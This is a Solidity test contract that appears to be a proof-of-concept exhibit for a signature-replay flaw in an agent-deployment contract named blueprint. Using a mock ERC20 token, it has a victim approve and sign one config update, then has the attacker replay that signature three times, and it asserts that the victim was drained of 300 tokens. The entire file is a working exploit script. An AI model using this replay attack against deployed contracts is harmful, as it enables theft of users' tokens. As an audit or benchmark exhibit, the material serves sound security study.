// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L07_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant VICTIM_PK = 0xB0B;
    bytes32 constant PID = bytes32(uint256(1));
    string constant CONFIG = "updatedConfig";
    string constant SERVER_URL = "app.crestal.network";
    string constant PROPOSAL = "base64Proposal";
    bytes32 reqId;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);

        _setupPayment();
        _victimApprove();
        _createVictimRequest();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Differential: direct variant cannot be invoked by attacker (not owner)
        vm.prank(attacker);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(address(mockToken), PID, reqId, CONFIG);

        bytes memory sig = _sign();
        uint256 before = mockToken.balanceOf(victim);
        _replay(sig, 3);
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(before - afterBal, 300e18, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimApprove() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createVictimRequest() private {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            PID, PROPOSAL, workerAddress, "server", address(mockToken)
        );
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(bytes memory sig, uint256 times) private {
        for (uint256 i = 0; i < times; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), PID, reqId, CONFIG, sig
            );
        }
    }
}
